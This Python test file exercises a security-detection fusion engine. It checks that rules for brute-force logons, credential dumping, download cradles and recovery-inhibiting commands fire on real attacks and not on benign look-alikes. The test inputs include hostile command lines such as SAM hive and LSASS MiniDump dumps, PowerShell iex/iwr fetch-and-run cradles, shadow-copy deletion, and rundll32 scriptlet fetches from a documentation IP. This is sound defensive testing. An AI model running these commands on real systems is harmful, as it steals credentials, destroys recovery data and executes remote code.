"""Second review of the batch 6 fixes (batch 7). One class per review item: the attack
shape that was lost or over-claimed, and the benign look-alike. Synthetic values only.
"""
import datetime as dt
import json
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import I as rules_identity, lib  # noqa: E402
from services.fusion import keys, render, schema  # noqa: E402
from services.fusion.mappers import map_agentic  # noqa: E402
from services.fusion.mappers import map_external  # noqa: E402

import test_fusion_c2_indicators as C2  # noqa: E402  (module, so pytest does not collect its classes here)
import test_fusion_rules_detections as D  # noqa: E402
import test_fusion_severity_inflation as SI  # noqa: E402
from test_fusion_rules_identity import WIN, win, graph, found  # noqa: E402


def _graph_of(*collections):
    """One graph from several collections (a re-collection of the same host)."""
    g = schema.FusionGraph(case_id="c")
    for i, data in enumerate(collections):
        ents, rels = map_agentic(data, run_id=f"r{i}")
        for e in ents:
            g.upsert(e)
        for r in rels:
            schema.sanitize_relationship(r)
            if r.src in g.entities and r.dst in g.entities:
                g.relate(r)
    rules_identity.derive(g)
    return g


def pass_seconds(name, g) -> float:
    """The time of the rules alone, without the copy of the graph to the engine and back."""
    args = (render.phase_cfg(),) if name == "detections" else ()
    why, _, _, seconds = getattr(lib, f"_rules_{name}_derive")(g, *args)
    if why:
        raise RuntimeError(why)
    return seconds


def thor_address_flags(line) -> list:
    """The flags of the address that a THOR line names."""
    ents, _ = map_agentic({"Generic.Scanner.ThorZIP/ThorResultsJson": [
        {"Line": json.dumps(line), "_hostname": "h", "_client_id": "C.1"}]}, run_id="r")
    return [e.flags for e in ents if e.id == "ioc:ip:203.0.113.50"]


class CompactionKeepsTheAttack(unittest.TestCase):                      # item 1
    """Past 300 hourly groups the old buckets were folded into one coarse group that
    fails the density gate: a brute force at hour 50 then success was lost."""

    def _rows(self, hours):
        rows = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=60 * h) for h in range(hours)]
        rows += [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=60 * 50 + 1 + i) for i in range(8)]
        rows.append(win("bob", "SRV1", 4624, 3, ip="10.1.1.7", ws="WKS7", at=60 * 50 + 12))
        return sorted(rows, key=lambda r: r["EventTime"])        # a log is read in time order

    def test_an_old_brute_force_survives_compaction(self):
        for hours in (200, 400):
            fs = found(graph({WIN: self._rows(hours)}), "Successful logon as 'corp\\bob' from 10.1.1.7 after")
            self.assertEqual(["high"], [f.severity for f in fs], hours)

    def test_compaction_still_bounds_a_quiet_history(self):
        rows = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=60 * h) for h in range(800)]
        _, rels = map_agentic({WIN: rows}, run_id="r1")
        logons = next(r.attrs["logons"] for r in rels if "logons" in r.attrs)
        self.assertLessEqual(len(logons), 300)
        self.assertEqual(800, sum(x["n"] for x in logons))


class ReCollectionCountsTheUnion(unittest.TestCase):                    # item 2
    def test_disjoint_failures_in_one_hour_add_up(self):
        a = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=i) for i in range(3)]
        b = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=20 + i) for i in range(3)]
        b.append(win("bob", "SRV1", 4624, 3, ip="10.1.1.7", ws="WKS7", at=30))
        fs = found(_graph_of({WIN: a}, {WIN: b}), "Successful logon as 'corp\\bob' from 10.1.1.7 after 6 failed")
        self.assertEqual(["high"], [f.severity for f in fs])

    def test_the_same_or_a_longer_reading_does_not_double(self):
        g1 = {"n": 3, "first": "2026-03-02T09:00:00", "last": "2026-03-02T09:02:00", "event_id": 4625}
        g2 = dict(g1, n=6, last="2026-03-02T09:12:00")                 # the same log, read later
        g3 = dict(g1, n=3, first="2026-03-02T09:20:00", last="2026-03-02T09:22:00")
        self.assertEqual([3], [x["n"] for x in keys.merge_logon_groups([g1], [dict(g1)])])
        self.assertEqual([6], [x["n"] for x in keys.merge_logon_groups([g1], [g2])])
        m = keys.merge_logon_groups(keys.merge_logon_groups([g1], [g3]), [dict(g1)])
        self.assertEqual([6], [x["n"] for x in m])
        # a third reading in the gap between two others adds up too
        g4 = dict(g1, n=2, first="2026-03-02T09:10:00", last="2026-03-02T09:11:00")
        self.assertEqual([8], [x["n"] for x in keys.merge_logon_groups(keys.merge_logon_groups([g1], [g3]), [g4])])


class AnAddressCarriedIsNoVerdict(unittest.TestCase):                   # item 3
    def _data(self, title):
        t = C2.InjectionTiers()
        d = t._rundll(fleet=1)
        d[C2.HAY] = t._named()
        d[C2.HAY][0]["Title"] = title
        return d

    def test_a_generic_network_rule_does_not_make_c2(self):
        (f,) = C2._about(C2._fuse(self._data("Unusual Process Network Connection")), 3300)
        self.assertEqual("high", f.severity)
        self.assertNotIn("C2", f.title)

    def test_a_rule_about_the_address_still_does(self):
        for title in ("Network Connection To A Known Bad Address", "Connection To Malicious IP",
                      "C2 Communication Detected"):
            (f,) = C2._about(C2._fuse(self._data(title)), 3300)
            self.assertEqual("critical", f.severity, title)

    def test_external_and_thor_alerts(self):
        def ext(rule):
            ents, _ = map_external({"External.edr": [{"n": {"ts": C2.T0, "host": "PC1", "dst_ip": "203.0.113.50",
                                                           "severity": "high", "rule": rule}}]},
                                   run_id="r", data_type="edr", label="x")
            return [e.flags for e in ents if e.id == "ioc:ip:203.0.113.50"]
        self.assertEqual([[]], ext("Unusual Process Network Connection"))
        self.assertEqual([["detection"]], ext("C2 beacon"))
        line = {"time": C2.T0, "hostname": "h", "level": "Alert", "module": "ProcessCheck",
                "message": "Suspicious process", "score": 90, "remote_ip": "203.0.113.50",
                "reason_1": "Unsigned program in a temp folder", "log_version": "v1.0.0"}
        self.assertEqual([[]], thor_address_flags(line))
        self.assertEqual([["detection"]], thor_address_flags(dict(line, reason_1="C2 address match")))

    def test_the_verdict_words(self):
        for t in ("Known Bad IP", "Malicious Domain Contacted", "Threat Intel Match", "C2 beacon", "IOC match",
                  "Connection to blocklisted address", "Command and Control traffic"):
            self.assertTrue(keys.verdict_on_address(t), t)
        for t in ("Unusual Process Network Connection", "Suspicious Network Connection",
                  "Malicious PowerShell Commandlets", "Rare outbound connection", "", None):
            self.assertFalse(keys.verdict_on_address(t), t)


class CredentialDumpingOperands(unittest.TestCase):                    # item 4
    def _cred(self, cmd, extra=None):
        data = {D.HAY: [D.hay("Some Rule", cmd)]}
        data.update(extra or {})
        fs = D.fuse(data)
        return [(f.title, f.severity) for f in fs
                if f.title.startswith(("Credential dumping", "Process memory dump"))]

    def test_a_subkey_or_a_printed_example_is_not_dumping(self):
        for cmd in (r"reg save HKLM\SYSTEM\CurrentControlSet\Services\Vendor C:\t\v.hiv",
                    r'cmd /c echo "reg save HKLM\SAM C:\t\s.hiv"',
                    r'Write-Output "reg save HKLM\SAM C:\t\s.hiv"',
                    r"cmd /c echo reg save HKLM\SAM C:\t\s.hiv > howto.txt",
                    r"Write-Host 'run: reg save HKLM\SECURITY sec.hiv'"):
            self.assertEqual([], self._cred(cmd), cmd)
        self.assertEqual("high", self._cred(r"reg save HKLM\SYSTEM C:\t\sys.hiv /y")[0][1])

    def test_comsvcs_names_lsass_only_when_shown(self):
        cmd = r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 620 C:\Users\Public\l.dmp full"
        ((title, sv),) = self._cred(cmd)
        self.assertEqual("medium", sv)
        self.assertNotIn("LSASS", title)
        self.assertIn("comsvcs", title)
        lsass = {"Windows.System.Pslist": [{"Pid": 620, "Ppid": 500, "Name": "lsass.exe",
                                            "Exe": r"C:\Windows\System32\lsass.exe",
                                            "CreateTime": "2026-03-01T08:00:00Z",
                                            "_hostname": "WS01", "_client_id": "C.WS01"}]}
        ((title, sv),) = self._cred(cmd, lsass)
        self.assertEqual("high", sv)
        self.assertIn("LSASS", title)
        ((title, sv),) = self._cred(r"rundll32 comsvcs.dll MiniDump (Get-Process lsass).Id C:\t\a.bin full")
        self.assertEqual(("high", True), (sv, "LSASS" in title))


class HugeCountsDoNotStopTheRule(unittest.TestCase):                    # item 5
    def test_an_overflowing_count_is_judged_and_other_sources_still_run(self):
        rows = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=0, count=10 ** 20, last=90),
                win("bob", "SRV1", 4624, 3, ip="10.1.1.7", ws="WKS7", at=95)]
        rows += [win("eve", "SRV2", 4625, 3, ip="10.1.1.8", ws="WKS8", at=i) for i in range(8)]
        rows.append(win("eve", "SRV2", 4624, 3, ip="10.1.1.8", ws="WKS8", at=10))
        g = graph({WIN: rows})
        self.assertTrue(found(g, "Successful logon as 'corp\\bob' from 10.1.1.7"))
        self.assertTrue(found(g, "Successful logon as 'corp\\eve' from 10.1.1.8"))


class LinearPasses(unittest.TestCase):                                  # item 6
    @staticmethod
    def _cred_graph(n):
        g = schema.FusionGraph(case_id="c")
        for i in range(n):
            e = schema.Entity(id=f"event:e{i}", type="event", label=f"x{i}",
                              attrs={"command": rf"reg save HKLM\SAM C:\t\s{i}.hiv", "_assets": ["asset:a"]},
                              first_seen="2026-03-02T10:00:00Z")
            g.upsert(e)
            g.add_finding(schema.Finding(id=f"f{i}", title=f"row {i}", severity="medium", confidence="medium",
                                         summary="", entity_ids=[e.id], kind="single"))
        return g

    def test_the_credential_pass_is_linear(self):
        def run(n):
            g = self._cred_graph(n)
            took = pass_seconds("detections", g)
            self.assertEqual(n, sum(f.title.startswith("Credential dumping") for f in g.findings))
            return took
        run(10)                                                 # the first use builds the patterns
        small, big = run(2000), run(8000)
        self.assertLess(big, 1.0)
        self.assertLess(big, 8 * max(small, 0.01))              # ~4x for 4x the rows, not ~16x

    def test_pairing_that_keeps_failing_is_linear(self):
        acts = ("vssadmin delete shadows /all /quiet & rem {}", "bcdedit /set {{default}} recoveryenabled no & rem {}")

        def judged(n, *more):
            g = schema.FusionGraph(case_id="c")
            g.upsert(schema.Entity(id="asset:a", type="asset", label="A"))
            # one record: nothing ever pairs
            for i, act, minute, record in [(i, i % 2, i * 59 // n, "r1") for i in range(n)] + list(more):
                g.upsert(schema.Entity(id=f"event:e{i}", type="event", label="x", first_seen=f"2026-03-02T10:{minute:02d}:00Z",
                                       attrs={"command": acts[act].format(i), "win_ids": [record], "_assets": ["asset:a"]}))
            took = pass_seconds("detections", g)
            (f,) = g.findings
            self.assertTrue(f.title.startswith("Recovery-inhibiting command"), f.title)
            return f.severity, took
        for n in (2000, 8000):
            severity, took = judged(n)
            self.assertEqual("high", severity)
            self.assertLess(took, 1.0, n)
        self.assertEqual("critical", judged(8000, (8000, 0, 30, "r2"))[0])     # two acts, two records


class DomainsCompareWhole(unittest.TestCase):                           # item 7
    """The agentic mapper keys an account by its domain's first label; accounts other
    sources put in the graph keep their FQDN, and the rule compared first labels."""

    def _g(self, made_dom, logon_doms):
        t = dt.datetime(2026, 3, 2, 9, 0, tzinfo=dt.timezone.utc)
        ev = schema.Entity(id="event:asset:C.DC1:mk", type="event", label="User account created",
                           anomaly=50, first_seen=t, attrs={"eid_num": 4720, "_assets": ["asset:endpoint:C.DC1"]})
        made = schema.Entity(id=f"account:domain:{made_dom}\\alice", type="account", label=f"{made_dom}\\alice",
                             attrs={"user": "alice", "domain": made_dom})
        ents, rels = [ev, made], [schema.Relationship(made.id, ev.id, "event_about", sources=["x"], ts=t)]
        for i, d in enumerate(logon_doms):
            a = schema.Entity(id=f"account:domain:{d}\\alice", type="account", label=f"{d}\\alice",
                              attrs={"user": "alice", "domain": d})
            ents.append(a)
            at = (t + dt.timedelta(hours=1, minutes=i)).strftime("%Y-%m-%dT%H:%M:%S")
            rels.append(schema.Relationship(a.id, f"asset:endpoint:C.SRV{i}", "authenticated", sources=["x"],
                                            attrs={"logons": [{"event_id": 4624, "logon_type": 10, "n": 1,
                                                               "src_ip": "10.0.0.8", "first": at, "last": at}]}))
        hosts = [win("bob", f"SRV{i}", 4624, 3, ip="10.0.0.9", at=0) for i in range(len(logon_doms))]
        return found(graph({WIN: hosts}, ents, rels), f"Account '{made_dom}\\alice' created")

    def test_two_fqdns_sharing_a_first_label_are_two_domains(self):
        self.assertFalse(self._g("corp.east", ["corp.west", "corp.west"]))
        self.assertTrue(self._g("corp.east", ["corp.east", "corp"]))

    def test_a_short_name_matches_its_one_fqdn_only(self):
        self.assertTrue(self._g("corp", ["corp.east", "corp.east"]))
        self.assertFalse(self._g("corp", ["corp.east", "corp.west"]))        # which corp: contradicted


class PowerShellTextIsNotCode(unittest.TestCase):                       # item 8
    def _sev(self, script):
        fs = D.fuse({D.HAY: [D.hay("Suspicious PowerShell", f"{D.PS} -enc {D.enc(script)}")]})
        return [f.severity for f in D.titled(fs, "download-and-execute")]

    def test_a_fetch_word_in_a_comment_or_a_printed_string_is_text(self):
        for script in ("$c = Get-Content .\\a.ps1 -Raw; iex $c  # was: (New-Object Net.WebClient).DownloadString(u)",
                       'Write-Output "iex (iwr https://example.org/script)"',
                       'echo "IEX (New-Object Net.WebClient).DownloadString(\'http://x\')"'):
            self.assertEqual(["medium"], self._sev(script), script)

    def test_the_cradle_itself_stays_high(self):
        self.assertEqual(["high"], self._sev(D.CRADLE))
        self.assertEqual(["high"], self._sev('$u = "http://203.0.113.7/a"; iex (iwr $u)'))


class BroadWmiPredicates(unittest.TestCase):                            # item 9
    def _sev(self, cmd):
        return [f.severity for f in D.titled(D.fuse({D.HAY: [D.hay("Shadow Copies Deletion", cmd)]}),
                                             "Recovery-inhibiting")]

    def test_like_and_or_are_not_selective(self):
        for cmd in ("wmic shadowcopy where \"ID like 'a%'\" delete",
                    "wmic shadowcopy where \"ID='{0a1b2c3d-1111-2222-3333-444455556666}' or ID like '%'\" delete",
                    "wmic shadowcopy where \"InstallDate < '20990101000000.000000-000'\" delete"):
            self.assertEqual(["high"], self._sev(cmd), cmd)

    def test_one_named_copy_is_selective(self):
        for cmd in ("wmic shadowcopy where \"ID='{0a1b2c3d-1111-2222-3333-444455556666}'\" delete",
                    "wmic shadowcopy where \"InstallDate='20260301101500.000000-000'\" delete"):
            self.assertEqual(["medium"], self._sev(cmd), cmd)


class AUrlIsNotADownload(unittest.TestCase):                            # item 10
    def _sev(self, cmd):
        d = C2.LolbinConnection()._data()
        d["Windows.System.Pslist"][0]["CommandLine"] = cmd
        return [f.severity for f in C2._fuse(d) if f.title.startswith("rundll32.exe holds an outbound")]

    def test_webdav_shapes_are_medium(self):
        for cmd in (r"rundll32.exe C:\Windows\system32\davclnt.dll,DavSetCookie files.example http://198.51.100.9/s",
                    r"rundll32.exe \\files.example@SSL\DavWWWRoot\x.dll,Entry https://198.51.100.9/"):
            self.assertEqual(["medium"], self._sev(cmd), cmd)

    def test_a_fetching_command_is_high(self):
        for cmd in ("rundll32.exe url.dll,OpenURL http://198.51.100.9/a.hta",
                    "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";"
                    "document.write();GetObject(\"script:http://198.51.100.9/a.sct\")"):
            self.assertEqual(["high"], self._sev(cmd), cmd)


class HexNamedBinary(unittest.TestCase):                                # item 11
    def _row(self, name, sha):
        path = "C:\\Program Files\\Vendor\\Cache\\" + name
        fs = SI.FileCopies()._rows({SI.REN: [SI.renamed(name, "certutil.exe", path, sha)]})
        (f,) = [f for t, f in fs.items() if t.startswith("Renamed binary")]
        return f

    def test_a_hex_name_that_is_not_its_hash_is_medium_and_says_so(self):
        f = self._row("ab" * 32 + ".exe", "cd" * 32)
        self.assertEqual(("medium", "hex-named-binary"), (f.severity, f.lowered_by["rule"]))
        self.assertNotIn("its own hash", f.summary)
        self.assertIn("not this file's", f.summary)

    def test_its_own_hash_or_an_unconfirmable_hash_name_stays_low(self):
        f = self._row("cd" * 32 + ".exe", "cd" * 32)
        self.assertEqual(("low", "content-addressed-store"), (f.severity, f.lowered_by["rule"]))
        self.assertIn("its own hash", f.summary)
        f = self._row("ab" * 20 + ".exe", "cd" * 32)          # a SHA1-sized name, only SHA256 known
        self.assertEqual(("low", "content-addressed-store"), (f.severity, f.lowered_by["rule"]))
        self.assertNotIn("its own hash", f.summary)


# ---- third review (batch 8): one class per item of codex-review-b7 --------------------
class ABridgingReadingKeepsTheDisjointSum(unittest.TestCase):           # b8 item 1
    """A reading that overlaps two disjoint ones must not collapse their sum."""

    def test_the_heaviest_disjoint_readings_count(self):
        import itertools
        a = {"n": 3, "first": "2026-03-02T09:00:00", "last": "2026-03-02T09:02:00", "event_id": 4625}
        b = dict(a, first="2026-03-02T09:20:00", last="2026-03-02T09:22:00")
        c = dict(a, n=2, first="2026-03-02T09:01:00", last="2026-03-02T09:21:00")
        for x, y, z in itertools.permutations((a, b, c)):
            m = keys.merge_logon_groups(keys.merge_logon_groups([dict(x)], [dict(y)]), [dict(z)])
            self.assertEqual([6], [g["n"] for g in m])
        big = dict(c, n=9)                                       # one reading holding more wins
        self.assertEqual([9], [g["n"] for g in keys.merge_logon_groups(keys.merge_logon_groups([a], [b]), [big])])

    def test_the_brute_force_survives_a_bridging_reading(self):
        a = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=i) for i in range(3)]
        b = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=20 + i) for i in range(3)]
        c = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=t) for t in (1, 21)]
        ok = win("bob", "SRV1", 4624, 3, ip="10.1.1.7", ws="WKS7", at=30)
        fs = found(_graph_of({WIN: a}, {WIN: b + [ok]}, {WIN: c}),
                   "Successful logon as 'corp\\bob' from 10.1.1.7 after 6 failed")
        self.assertEqual(["high"], [f.severity for f in fs])


class PrintedSubexpressionsRun(unittest.TestCase):                     # b8 item 2
    """$(...) inside a printed argument executes; a single-quoted one does not."""

    def test_a_cradle_in_a_printed_subexpression_is_code(self):
        sev = PowerShellTextIsNotCode()._sev
        self.assertEqual(["high"], sev('Write-Output "$(iex (iwr https://example.org/a))"'))
        self.assertEqual(["medium"], sev("Write-Output '$(iex (iwr https://example.org/a))'"))
        self.assertEqual(["medium"], sev('Write-Output "iex (iwr https://example.org/script)"'))

    def test_credential_dumping_in_a_printed_subexpression_is_found(self):
        cred = CredentialDumpingOperands()._cred
        for cmd in (r"Write-Output $(reg save HKLM\SAM C:\t\s.hiv)",
                    r'Write-Output "$(reg save HKLM\SAM C:\t\s.hiv)"'):
            self.assertEqual(["high"], [s for _, s in cred(cmd)], cmd)
        for cmd in (r"Write-Output '$(reg save HKLM\SAM C:\t\s.hiv)'",
                    r"Write-Output $(Get-Date) reg save HKLM\SAM C:\t\s.hiv"):
            self.assertEqual([], cred(cmd), cmd)


class AFileVerdictIsNoAddressVerdict(unittest.TestCase):               # b8 item 3
    def test_a_known_bad_file_rule_does_not_make_c2(self):
        (f,) = C2._about(C2._fuse(AnAddressCarriedIsNoVerdict()._data("Known Bad File Detected")), 3300)
        self.assertEqual("high", f.severity)
        self.assertNotIn("C2", f.title)

    def test_every_path_reads_the_subject(self):
        for t in ("Known Bad File Detected", "Malicious File Network Connection", "known_bad_file"):
            self.assertFalse(keys.verdict_on_address(t), t)
        for t in ("Known Bad IP", "Known Malicious IP Address", "Malicious Domain", "C2 address",
                  "Malicious Outbound Connection"):
            self.assertTrue(keys.verdict_on_address(t), t)
        ents, _ = map_external({"External.edr": [{"n": {"ts": C2.T0, "host": "PC1", "dst_ip": "203.0.113.50",
                                                       "severity": "high", "rule": "Known Bad File Detected"}}]},
                               run_id="r", data_type="edr", label="x")
        self.assertEqual([[]], [e.flags for e in ents if e.id == "ioc:ip:203.0.113.50"])
        line = {"time": C2.T0, "hostname": "h", "level": "Alert", "module": "Filescan",
                "message": "Known bad file detected", "score": 90, "remote_ip": "203.0.113.50",
                "log_version": "v1.0.0"}
        self.assertEqual([[]], thor_address_flags(line))


class WebDavByItsOperands(unittest.TestCase):                           # b8 item 4
    def test_a_scriptlet_named_like_the_webdav_dll_is_still_a_fetch(self):
        cmd = ("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";"
               "document.write();GetObject(\"script:http://198.51.100.9/davclnt.sct\")")
        self.assertEqual(["high"], AUrlIsNotADownload()._sev(cmd))
        AUrlIsNotADownload().test_webdav_shapes_are_medium()


class BruteForceScanIsLinear(unittest.TestCase):                        # b8 item 5
    """A source failing 5 times every hour keeps every hour bucket; the scan of them
    was quadratic (8k buckets: ~4.6 s)."""

    def test_hourly_failures_without_and_with_a_success(self):
        def run(n, success):
            rows = [win("bob", "SRV1", 4625, 3, ip="10.1.1.7", ws="WKS7", at=60 * h, count=5) for h in range(n)]
            if success:
                rows.append(win("bob", "SRV1", 4624, 3, ip="10.1.1.7", ws="WKS7", at=60 * (n - 1) + 5))
            ents, rels = map_agentic({WIN: rows}, run_id="r1")
            g = schema.FusionGraph(case_id="c")
            for e in ents:
                g.upsert(e)
            for r in rels:
                schema.sanitize_relationship(r)
                if r.src in g.entities and r.dst in g.entities:
                    g.relate(r)
            return pass_seconds("identity", g), found(g, "Successful logon as 'corp\\bob' from 10.1.1.7 after")
        for success in (False, True):
            (small, _), (big, fs) = run(2000, success), run(8000, success)
            self.assertLess(big, 1.5, success)
            self.assertLess(big, 8 * max(small, 0.02), success)  # ~4x for 4x the buckets, not ~16x
            self.assertEqual(success, bool(fs))


if __name__ == "__main__":
    unittest.main()
